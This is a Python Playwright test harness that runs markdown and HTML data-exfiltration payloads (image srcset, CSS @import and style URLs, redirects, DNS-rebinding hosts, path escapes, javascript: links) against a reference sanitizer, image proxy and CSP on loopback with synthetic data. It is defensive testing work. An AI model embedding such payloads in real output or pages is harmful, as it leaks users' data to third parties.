#!/usr/bin/env python3
"""Step 3: run every step 1 and step 2 attack case against the reference renderer
(demo/safe.js, page /safe) and reference proxy (demo/safe_ref.py, route /rproxy),
plus benign cases, extra proxy rule cases, and CSP only controls, in headless
Chromium and Firefox. Loopback only. Synthetic data only. No LLM.

Usage: python3 verify/run_step3.py [--browsers chromium,firefox] [--only id1,id2] [--report-only]
"""
import argparse, importlib.metadata, json, os, platform, random, string, subprocess, sys, time, urllib.request
from urllib.parse import urlparse
from playwright.sync_api import sync_playwright

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
VDIR = os.path.join(ROOT, "verify"); S3 = os.path.join(VDIR, "step3")
RAW, SHOTS = os.path.join(S3, "raw"), os.path.join(S3, "screenshots")
PORT_A, PORT_B = 48741, 48742
A, B = f"http://127.0.0.1:{PORT_A}", f"http://127.0.0.1:{PORT_B}"
SAFE = "Reference renderer: template parse, allowlist rebuild, images via /rproxy, links via allowlist or /leave"
RAWR = "CONTROL: sanitizer bypassed (raw innerHTML) to test the page CSP alone"

def s2_target(t, ch, run):
    return {"direct-B": f"{B}/collect?data=SYNTHETIC_ONLY&case={ch}&run={run}",
            "redirect-to-A": f"{A}/assets/redirect?case={ch}&run={run}",
            "redirect-to-B": f"{A}/assets/redirect-xorigin?case={ch}&run={run}"}[t]

def s2_markup(ch, target, run):
    return {
        "md-autolink": f"Status page: {target}",
        "srcset": f'<img src="/assets/ok.svg?run={run}" srcset="{target} 1x" alt="status">',
        "picture": f'<picture><source srcset="{target}"><img src="/assets/ok.svg?run={run}" alt="status"></picture>',
        "css-style-attr": f"<div style=\"width:48px;height:48px;border:1px solid #444;background-image:url('{target}')\"></div>",
        "css-style-tag": f"<div><style>.st-{run}{{width:48px;height:48px;border:1px solid #444;background-image:url('{target}')}}</style><div class=\"st-{run}\"></div></div>",
        "css-import": f"<div><style>@import url('{target}');</style>styled text</div>",
        "css-import-string": f"<div><style>@import url('{target}');</style>styled text</div>",
        "css-import-raw": f"<div><style>@import url('{target}');</style>styled text</div>",
        "unfurl": f"Status page: {target}",
        "proxy-firsthop": f'<img src="{target}">',
        "proxy-perhop": f'<img src="{target}">',
    }[ch]

S2_CHANNELS = ["md-autolink", "srcset", "picture", "css-style-attr", "css-style-tag", "css-import",
               "css-import-string", "css-import-raw", "unfurl", "proxy-firsthop", "proxy-perhop"]
S2_TARGETS = ["direct-B", "redirect-to-A", "redirect-to-B"]

def build_cases():
    C = []
    def add(cid, group, origin, src, mode="safe", variant="strict", opts=None, click=False, expect=None, desc="", rep="uri"):
        C.append(dict(id=cid, group=group, origin=origin, src=src, mode=mode, variant=variant, rep=rep, opts=opts or {},
                      click=click, expect=expect or {}, desc=desc))
    # Step 1 cases, same markup as demo/index.html
    add("s1-unsafe", "step1 attack", "step 1 case 1 and 2 (img src /collect)", lambda r: f'<img src="/collect?data=SYNTHETIC_ONLY&case=unsafe&run={r}" alt="status">',
        expect=dict(leak=False, proxy_refused=True, img_loaded=False))
    add("s1-allowed", "step1 attack", "step 1 case 3 (allowed SVG asset)", lambda r: f'<img src="/assets/ok.svg?case=allowed&run={r}" alt="status">',
        expect=dict(leak=False, proxy_refused=True, img_loaded=False), desc="SVG is not on the proxy content type list, so the step 1 'allowed' SVG is refused on purpose")
    add("s1-redirect", "step1 attack", "step 1 case 4 (same origin 302)", lambda r: f'<img src="/assets/redirect?case=redirect&run={r}" alt="status">',
        expect=dict(leak=False, proxy_refused=True, chain_final=A + "/collect", img_loaded=False))
    add("s1-redirect-xorigin", "step1 attack", "step 1 CSP control (302 to second origin)", lambda r: f'<img src="/assets/redirect-xorigin?case=redirect-xorigin&run={r}" alt="status">',
        expect=dict(leak=False, proxy_refused=True, chain_final=B + "/collect", img_loaded=False))
    # Step 2: every channel and target
    for ch in S2_CHANNELS:
        for t in S2_TARGETS:
            e = dict(leak=False)
            if ch == "md-autolink": e.update(popup_path="/leave")
            if ch == "unfurl": e.update(no_preview=True)
            if ch.startswith("proxy"):
                e.update(proxy_refused=True)
                if t != "direct-B": e.update(chain_final=(A + "/collect") if t == "redirect-to-A" else (B + "/collect"))
            add(f"s2-{ch}-{t}", "step2 attack", f"step 2 {ch}, {t}",
                (lambda ch, t: lambda r: s2_markup(ch, s2_target(t, ch, r), r))(ch, t), click=(ch == "md-autolink"), expect=e)
    for t in S2_TARGETS:
        e = dict(leak=False, preview_refused=True)
        add(f"s3-unfurl-optin-{t}", "new attack", f"link preview turned on, {t}",
            (lambda t: lambda r: f"Status page: {s2_target(t, 'unfurl-optin', r)}")(t), opts={"previews": True}, expect=e)
    # Extra proxy rule cases
    add("s3-allowlisted-host-redirect", "new attack", "allowlisted remote host redirects to its own /collect",
        lambda r: f"![chart]({B}/assets/redirect?case=allowlisted-host-redirect&run={r})", expect=dict(leak=False, proxy_refused=True, chain_final=B + "/collect"))
    add("s3-dns-loopback-name", "new attack", "allowlisted hostname whose DNS answer is loopback",
        lambda r: f"![chart](http://cdn-rebind.test:{PORT_B}/assets/ok.png?run={r})", expect=dict(leak=False, proxy_refused=True, reason="non public", no_b_hit=True))
    add("s3-dns-private-name", "new attack", "allowlisted hostname whose DNS answer is 10.x",
        lambda r: f"![chart](http://cdn-internal.test/assets/ok.png?run={r})", expect=dict(leak=False, proxy_refused=True, reason="non public"))
    add("s3-size-cap", "new attack", "2 MB body labelled image/png",
        lambda r: f"![chart](/assets/big.png?run={r})", expect=dict(leak=False, proxy_refused=True, reason="too large", img_loaded=False))
    add("s3-ctype-html", "new attack", "text/html under /assets/",
        lambda r: f"![chart](/assets/page.html?run={r})", expect=dict(leak=False, proxy_refused=True, reason="content type", img_loaded=False))
    add("s3-ctype-mismatch", "new attack", "HTML body served as image/png",
        lambda r: f"![chart](/assets/fake.png?run={r})", expect=dict(leak=False, proxy_refused=True, reason="does not match", img_loaded=False))
    add("s3-dotdot-path", "new attack", "path escape /assets/%2e%2e/collect",
        lambda r: f"![chart](/assets/%2e%2e/collect?data=SYNTHETIC_ONLY&case=dotdot&run={r})", expect=dict(leak=False, proxy_refused=True))
    add("s3-js-and-data", "new attack", "javascript: links and a data: image",
        lambda r: f'[click](javascript:alert(1)) <a href="javascript:alert(2)">two</a> <img src="data:image/png;base64,iVBORw0KGgo=" alt="d"> run {r}',
        expect=dict(leak=False, no_js_href=True, no_img=True))
    # Benign cases
    add("ok-img-local", "benign", "markdown image on the app origin", lambda r: f"Chart: ![chart](/assets/ok.png?case=ok-img-local&run={r})",
        expect=dict(leak=False, img_loaded=True, proxy_served=True))
    add("ok-img-remote", "benign", "HTML image on the allowlisted second origin", lambda r: f'<p>Chart <img src="{B}/assets/ok.png?case=ok-img-remote&run={r}" alt="chart"></p>',
        expect=dict(leak=False, img_loaded=True, proxy_served=True))
    add("ok-formatting", "benign", "plain formatting survives", lambda r: f"<p><strong>bold</strong> <em>em</em> <code>code</code></p><ul><li>item {r}</li></ul>",
        expect=dict(leak=False, formatting=True))
    add("ok-link", "benign", "plain link to an allowlisted page, clicked", lambda r: f"Docs: [status page]({B}/pages/status?case=ok-link&run={r})",
        click=True, expect=dict(leak=False, popup_origin=B, popup_path="/pages/status"))
    add("ok-link-other", "benign", "plain link to a non allowlisted page, clicked", lambda r: f"See [the report]({A}/pages/status?case=ok-link-other&run={r})",
        click=True, expect=dict(leak=False, popup_path="/leave"), desc="works, but lands on the leave page first")
    add("ok-preview-optin", "benign", "link preview turned on for an allowlisted page", lambda r: f"Docs: {B}/pages/status?case=ok-preview&run={r}",
        opts={"previews": True}, expect=dict(leak=False, preview_title=True))
    # CSP only controls: sanitizer bypassed
    add("ctl-strict-img-collect", "control", "raw img src /collect, strict CSP", lambda r: f'<img src="/collect?data=SYNTHETIC_ONLY&case=ctl&run={r}">',
        mode="raw", expect=dict(leak=False, violation=True))
    add("ctl-strict-srcset-redirect-to-A", "control", "raw srcset to same origin 302, strict CSP (img-src /rproxy path)",
        lambda r: f'<img srcset="{A}/assets/redirect?case=ctl&run={r} 1x">', mode="raw", expect=dict(leak=False, violation=True))
    add("ctl-self-srcset-redirect-to-A", "control", "raw srcset to same origin 302, CSP variant img-src 'self'",
        lambda r: f'<img srcset="{A}/assets/redirect?case=ctl&run={r} 1x">', mode="raw", variant="self", expect=dict(leak=True, where="A"),
        desc="expected to leak: reproduces step 1, origin only CSP has no path boundary")
    add("ctl-self-srcset-redirect-to-B", "control", "raw srcset to 302 to B, CSP variant img-src 'self'",
        lambda r: f'<img srcset="{A}/assets/redirect-xorigin?case=ctl&run={r} 1x">', mode="raw", variant="self",
        expect=dict(leak=False, violation=True, report_correlated=B + "/collect"))
    add("ctl-self-srcset-redirect-to-B-reportto", "control", "same, but the CSP carries report-uri AND report-to (Reporting-Endpoints)",
        lambda r: f'<img srcset="{A}/assets/redirect-xorigin?case=ctl&run={r} 1x">', mode="raw", variant="self", rep="both",
        expect=dict(leak=False, violation=True), desc="report delivery recorded as an observation, not a pass condition")
    add("ctl-strict-style-import", "control", "raw <style>@import to B, strict CSP", lambda r: f"<div><style>@import url('{B}/collect?data=SYNTHETIC_ONLY&case=ctl&run={r}');</style>x</div>",
        mode="raw", expect=dict(leak=False, violation=True))
    add("ctl-strict-style-attr", "control", "raw style attribute background to B, strict CSP",
        lambda r: f"<div style=\"width:40px;height:40px;background-image:url('{B}/collect?data=SYNTHETIC_ONLY&case=ctl&run={r}')\"></div>", mode="raw", expect=dict(leak=False, violation=True))
    return C

def http(method, url):
    req = urllib.request.Request(url, method=method, data=b"" if method == "POST" else None)
    with urllib.request.urlopen(req, timeout=5) as r: return json.loads(r.read() or b"{}")

def start_servers():
    procs = []
    for port, extra, name in ((PORT_B, {}, "B"), (PORT_A, {"DEMO_XORIGIN": B}, "A")):
        env = dict(os.environ, RESULTS_PATH=os.path.join(RAW, f"server{name}_results.json"), **extra)
        p = subprocess.Popen([sys.executable, os.path.join(ROOT, "demo", "server.py"), str(port)], env=env,
                             stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        line = p.stdout.readline().strip()
        if not line.startswith("READY"): raise SystemExit(f"server {name} failed: {line}")
        procs.append(p)
    return procs

def rid(): return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(8))

ALLOWED_BROWSER_PATHS = {"/rproxy", "/results-all", "/safe-preview", "/leave", "/safe.css", "/safe.js", "/csp-report", "/favicon.ico"}

def run_one(browser, bname, c):
    for base in (A, B): http("POST", base + "/reset")
    run = f"s3{rid()}-{rid()}"
    src = c["src"](run)
    ctx = browser.new_context(viewport={"width": 1100, "height": 1500})
    net, console = [], []
    ctx.on("request", lambda r: net.append({"event": "request", "url": r.url, "type": r.resource_type,
        "redirected_from": r.redirected_from.url if r.redirected_from else None}))
    ctx.on("response", lambda r: net.append({"event": "response", "url": r.url, "status": r.status, "location": r.headers.get("location"), "csp": r.headers.get("content-security-policy"),
        "refused": r.headers.get("x-refproxy-refused")}))
    ctx.on("requestfailed", lambda r: net.append({"event": "requestfailed", "url": r.url, "failure": r.failure}))
    page = ctx.new_page()
    page.on("console", lambda m: console.append(f"{m.type}: {m.text}"))
    page.goto(f"{A}/safe?csp={c['variant']}&rep={c['rep']}", wait_until="networkidle")
    mark = len(net)
    decisions = page.evaluate("([l, rt, s, r, m, o]) => runCase(l, rt, s, r, m, o)",
                              [c["id"], RAWR if c["mode"] == "raw" else SAFE + (" (previews on)" if c["opts"].get("previews") else ""), src, run, c["mode"], c["opts"]])
    page.wait_for_timeout(1500)
    popup_url = popup_text = None
    if c["click"]:
        page.evaluate("r => refresh(r)", run); page.wait_for_timeout(300)
        pre_click = {"server_rows": [r for s in http("GET", A + "/results-all").values() if s for r in s.get("requests", []) if r["run"] == run]}
        page.screenshot(path=os.path.join(SHOTS, f"{bname}_{c['id']}_preclick.png"), full_page=True)
        with ctx.expect_page() as pop:
            page.locator("#out a").first.click()
        popup = pop.value
        try: popup.wait_for_load_state("load", timeout=5000)
        except Exception: pass
        page.wait_for_timeout(600)
        popup_url = popup.url
        try: popup_text = popup.inner_text("body")[:400]
        except Exception: popup_text = None
        popup.screenshot(path=os.path.join(SHOTS, f"{bname}_{c['id']}_popup.png"))
        popup.close()
    else: pre_click = None
    try: page.wait_for_load_state("networkidle", timeout=4000)
    except Exception: pass
    page.wait_for_timeout(2500 if c["group"] == "control" else 800)  # let report-uri / report-to posts arrive
    page.evaluate("r => refresh(r)", run); page.wait_for_timeout(400)
    dom = page.evaluate("""() => ({
        imgs: [...document.querySelectorAll('#out img')].map(i => ({src: i.getAttribute('src'), complete: i.complete, naturalWidth: i.naturalWidth})),
        links: [...document.querySelectorAll('#out a')].map(a => a.getAttribute('href')),
        html: document.getElementById('out').innerHTML,
        previews: document.getElementById('previews').textContent,
        violations: window.__csp})""")
    shot = os.path.join(SHOTS, f"{bname}_{c['id']}.png")
    page.screenshot(path=shot, full_page=True)
    ctx.close()
    allres = http("GET", A + "/results-all")
    srv = {k: [r for r in (v or {}).get("requests", []) if r["run"] == run] for k, v in allres.items()}
    # Both servers are reset before every run, so every report on A belongs to this run. Inline
    # violations (style) carry blocked-uri "inline" and no run ID, so they cannot be matched by ID.
    reports = list(allres["A"]["csp_reports"])
    return {"browser": bname, "case": c["id"], "group": c["group"], "origin": c["origin"], "desc": c["desc"], "mode": c["mode"],
            "csp_variant": c["variant"], "report_mode": c["rep"], "page_csp": next((n.get("csp") for n in net[:mark] if n["event"] == "response" and "/safe?" in n["url"]), None), "opts": c["opts"], "source": src, "run_id": run, "decisions": decisions, "dom": dom,
            "pre_click": pre_click, "popup_url": popup_url, "popup_text": popup_text, "csp_reports": reports, "console": console,
            "network_page_load": net[:mark], "network_case": net[mark:], "server": srv,
            "ledger_A": [e for e in allres["A"].get("redirect_ledger", []) if e.get("run") == run],
            "screenshot": os.path.relpath(shot, ROOT), "expect": c["expect"]}

def blocked_of(r):
    b = r.get("body")
    if isinstance(b, dict): return (b.get("csp-report") or {}).get("blocked-uri") or ""
    if isinstance(b, list): return ",".join(((x.get("body") or {}).get("blockedURL") or "") for x in b if isinstance(x, dict))
    return ""

def analyse(rec):
    e = rec["expect"]; fails, obs = [], []
    # Firefox sometimes requests /favicon.ico, which the path scoped img-src blocks. Count that noise separately.
    allrep = rec.get("csp_reports_all", rec["csp_reports"]); rec["csp_reports_all"] = allrep
    rec["favicon_reports"] = sum(1 for r in allrep if blocked_of(r).endswith("/favicon.ico"))
    rec["csp_reports"] = [r for r in allrep if not blocked_of(r).endswith("/favicon.ico")]
    hits = {s: [r for r in rec["server"][s] if r["path"] == "/collect"] for s in ("A", "B")}
    leak_where = [s for s in ("A", "B") if hits[s]]
    who = sorted({("server" if any(k in r["user_agent"] for k in ("RefProxy", "urllib")) else "browser") for s in leak_where for r in hits[s]})
    obs.append(f"LEAK to {'+'.join(leak_where)} by {'/'.join(who)}" if leak_where else "no /collect hit")
    if e.get("leak"):
        if e.get("where") not in leak_where: fails.append("expected leak not seen")
    elif leak_where: fails.append("LEAK")
    if rec["pre_click"] and [r for r in rec["pre_click"]["server_rows"] if r["path"] == "/collect"]: fails.append("leak before click")
    prox = [r for s in ("A",) for r in rec["server"][s] if r["path"] == "/rproxy"]
    decisions = [r["extra"]["decision"] for r in prox]
    if prox: obs.append("proxy: " + "; ".join(decisions))
    if e.get("proxy_refused"):
        if not prox: fails.append("no proxy request")
        elif all(d == "served" for d in decisions) or not any(d != "served" for d in decisions): fails.append("proxy did not refuse")
    if e.get("reason") and not any(e["reason"] in d for d in decisions): fails.append(f"refusal reason missing '{e['reason']}'")
    if e.get("proxy_served") and "served" not in decisions: fails.append("proxy did not serve")
    if e.get("chain_final"):
        finals = [r["extra"]["chain"][-1]["url"] for r in prox if r["extra"].get("chain")]
        if not any(f.startswith(e["chain_final"]) for f in finals): fails.append("chain does not name final target")
        else: obs.append("chain records final target " + e["chain_final"].replace(A, "A").replace(B, "B"))
    if e.get("no_b_hit") and rec["server"]["B"]: fails.append("server B was contacted")
    loaded = [i for i in rec["dom"]["imgs"] if i["complete"] and i["naturalWidth"] > 0]
    if "img_loaded" in e:
        if e["img_loaded"] and not loaded: fails.append("image did not load")
        if not e["img_loaded"] and loaded: fails.append("image loaded")
        obs.append(f"image loaded: {bool(loaded)}")
    if e.get("no_img") and rec["dom"]["imgs"]: fails.append("img element present")
    if e.get("no_js_href") and any((h or "").lower().startswith("javascript") for h in rec["dom"]["links"]): fails.append("javascript href present")
    if e.get("formatting"):
        h = rec["dom"]["html"]
        if not all(t in h for t in ("<strong>", "<em>", "<code>", "<li>")): fails.append("formatting lost")
    if e.get("popup_path"):
        pu = urlparse(rec["popup_url"] or "")
        if pu.path != e["popup_path"] or (e.get("popup_origin") and f"{pu.scheme}://{pu.netloc}" != e["popup_origin"]): fails.append(f"popup at {rec['popup_url']}")
        obs.append("click opened " + (rec["popup_url"] or "nothing").replace(A, "A").replace(B, "B").split("?")[0])
    prev = [r for r in rec["server"]["A"] if r["path"] == "/safe-preview"]
    if e.get("no_preview") and prev: fails.append("preview request made")
    if e.get("no_preview"): obs.append(f"preview requests: {len(prev)}")
    if e.get("preview_refused"):
        if not prev or any(r["extra"]["decision"] == "served" for r in prev): fails.append("preview not refused")
        obs.append("preview: " + "; ".join(r["extra"]["decision"] for r in prev))
    if e.get("preview_title"):
        if not any(r["extra"].get("title") for r in prev): fails.append("no preview title")
        obs.append("preview: " + "; ".join(str(r["extra"].get("title")) for r in prev))
    viol = [v for v in rec["dom"]["violations"]]
    rep_corr = [c for r in rec["csp_reports"] for c in (r.get("correlated") or [])]
    if e.get("violation") and not viol: fails.append("no CSP violation")
    if viol or rec["csp_reports"]: obs.append(f"CSP violations {len(viol)}, reports {len(rec['csp_reports'])}")
    if e.get("report_correlated"):
        locs = [x["location"] for c in rep_corr for x in c["server_redirects"]]
        if not any(l.startswith(e["report_correlated"]) for l in locs): fails.append("report not joined to real target")
        else: obs.append("report blocked-uri " + ", ".join(c["blocked"].replace(A, "A").split("?")[0] for c in rep_corr) + " joined to " + e["report_correlated"].replace(B, "B"))
    if rec["mode"] == "safe":
        allowed = set(ALLOWED_BROWSER_PATHS)
        stray = [n["url"] for n in rec["network_case"] if n["event"] == "request" and urlparse(n["url"]).path not in allowed
                 and not (e.get("popup_origin") and n["url"].startswith(e["popup_origin"] + e.get("popup_path", "")))]
        if stray: fails.append("browser requested outside the proxy: " + ", ".join(stray))
        rec["stray_browser_requests"] = stray
        if viol:
            h = rec["dom"]["html"].lower()
            if any(k in h for k in ("style", "srcset", "<source", "@import", "<picture")):
                fails.append("sanitizer output still contains a risky construct"); obs.append("CSP had to act on sanitizer output")
            else: obs.append("violation fired while parsing the input in an inert template; rendered output was clean")
    rec.update({"leak_where": leak_where, "fetched_by": who, "failures": fails, "verdict": "PASS" if not fails else "FAIL",
                "observed": "; ".join(obs), "csp_violation_count": len(viol), "csp_report_count": len(rec["csp_reports"]),
                "report_formats": sorted({r["content_type"] for r in rec["csp_reports"]})})
    return rec

def main():
    ap = argparse.ArgumentParser(); ap.add_argument("--browsers", default="chromium,firefox")
    ap.add_argument("--only", default=""); ap.add_argument("--report-only", action="store_true")
    args = ap.parse_args()
    cases = build_cases()
    if args.only: cases = [c for c in cases if c["id"] in args.only.split(",")]
    if args.report_only:
        env = json.load(open(os.path.join(RAW, "summary.json")))["env"]
        order = {(b, c["id"]): i for i, (b, c) in enumerate((b, c) for b in env["browsers"] for c in cases)}
        recs = [json.load(open(os.path.join(RAW, f))) for f in os.listdir(RAW) if f.endswith(".json") and f != "summary.json" and not f.startswith("server")]
        recs = [analyse(r) for r in recs if (r["browser"], r["case"]) in order]; recs.sort(key=lambda r: order[(r["browser"], r["case"])])
        for r in recs:
            with open(os.path.join(RAW, f"{r['browser']}_{r['case']}.json"), "w") as f: json.dump(r, f, indent=2, default=str)
        write_summary(env, recs)
        return write_md(env, recs, cases)
    for d in (RAW, SHOTS):
        os.makedirs(d, exist_ok=True)
        if not args.only:
            for f in os.listdir(d): os.remove(os.path.join(d, f))
    procs = start_servers()
    env = {"python": platform.python_version(), "playwright": importlib.metadata.version("playwright"),
           "started": time.strftime("%Y-%m-%d %H:%M:%S %Z"), "browsers": {}}
    osr = dict(l.strip().split("=", 1) for l in open("/etc/os-release") if "=" in l)
    env["os"] = f"{osr.get('PRETTY_NAME','').strip(chr(34))}, kernel {platform.release()}"
    results = []
    try:
        with sync_playwright() as p:
            for bname in args.browsers.split(","):
                browser = getattr(p, bname).launch(headless=True); env["browsers"][bname] = browser.version
                for c in cases:
                    rec = analyse(run_one(browser, bname, c))
                    with open(os.path.join(RAW, f"{bname}_{c['id']}.json"), "w") as f: json.dump(rec, f, indent=2, default=str)
                    results.append(rec)
                    print(f"{bname:8} {c['id']:34} {rec['verdict']:5} {rec['observed']} {rec['failures'] or ''}", flush=True)
                browser.close()
    finally:
        for pr in procs: pr.terminate()
    env["finished"] = time.strftime("%Y-%m-%d %H:%M:%S %Z")
    if args.only: return
    write_summary(env, results)
    write_md(env, results, cases)

def write_summary(env, results):
    keys = ("browser", "case", "group", "run_id", "verdict", "observed", "failures", "leak_where", "csp_violation_count", "csp_report_count", "favicon_reports", "report_formats", "screenshot")
    with open(os.path.join(RAW, "summary.json"), "w") as f:
        json.dump({"env": env, "results": [{k: r.get(k) for k in keys} for r in results]}, f, indent=2)

def write_md(env, results, cases):
    br = list(env["browsers"])
    idx = {(r["browser"], r["case"]): r for r in results}
    L = ["<!-- STEP3 START -->", "## Step 3: reference renderer and proxy", "",
         "Generated by `verify/run_step3.py`. Loopback only, synthetic data only, no LLM. The renderer (`demo/safe.js`, page `/safe`) and proxy (`demo/safe_ref.py`, route `/rproxy`) are reference models written for this kit, not products.", "",
         f"* Run started {env['started']}, finished {env['finished']}",
         f"* OS: {env['os']}; Python {env['python']}; Playwright for Python {env['playwright']}"]
    L += [f"* {b} {v} (headless, Playwright build)" for b, v in env["browsers"].items()]
    L += ["* WebKit not tested (same missing system libraries as steps 1 and 2).", "",
          "PASS means the observation matched the expectation. For attack cases that means no `/collect` hit on either server, no browser request outside `/rproxy` and the app's own routes, and the specific refusal listed. For benign cases it means the feature still works. Controls bypass the sanitizer on purpose to test the CSP alone; one of them is expected to leak.", "",
          "| Group | Case | Tests | " + " | ".join(br) + " | Observed (" + br[0] + ") |", "|" + "---|" * (4 + len(br))]
    for c in cases:
        cells = [idx[(b, c["id"])]["verdict"] if (b, c["id"]) in idx else "not run" for b in br]
        r0 = idx.get((br[0], c["id"]))
        L.append(f"| {c['group']} | `{c['id']}` | {c['origin']} | " + " | ".join(f"**{x}**" for x in cells) + f" | {(r0 or {}).get('observed', '').replace('|', '/')} |")
    fails = [r for r in results if r["verdict"] != "PASS"]
    L += ["", f"{len(results)} runs, {len(results) - len(fails)} PASS, {len(fails)} FAIL.", ""]
    if fails:
        L += ["Failures:", ""] + [f"* {r['browser']} `{r['case']}`: {'; '.join(r['failures'])}. Raw file `verify/step3/raw/{r['browser']}_{r['case']}.json`." for r in fails] + [""]
    diff = [c["id"] for c in cases if len({idx[(b, c['id'])]["observed"] for b in br if (b, c["id"]) in idx}) > 1]
    if diff:
        L += ["Cases where the observation text differed between browsers (verdicts may still match):", ""]
        for cid in diff: L += [f"* `{cid}`: " + " / ".join(f"{b}: {idx[(b, cid)]['observed']}" for b in br if (b, cid) in idx)]
        L.append("")
    notes = os.path.join(VDIR, "NOTES_step3.md")
    if os.path.exists(notes): L += [open(notes).read().rstrip(), ""]
    L += ["Evidence: `verify/step3/raw/<browser>_<case>.json` (source, sanitizer decisions, rendered DOM, browser network events, server rows and proxy hop chains for the run ID on both servers, CSP events and reports with the server side join) and `verify/step3/screenshots/<browser>_<case>.png` (plus `_preclick` and `_popup` for clicked links).", "<!-- STEP3 END -->", ""]
    block = "\n".join(L)
    path = os.path.join(VDIR, "RESULTS.md"); cur = open(path).read()
    if "<!-- STEP3 START -->" in cur:
        cur = cur.split("<!-- STEP3 START -->")[0] + block + cur.split("<!-- STEP3 END -->", 1)[1].lstrip("\n")
    else: cur = cur.rstrip() + "\n\n" + block
    with open(path, "w") as f: f.write(cur)

if __name__ == "__main__":
    main()
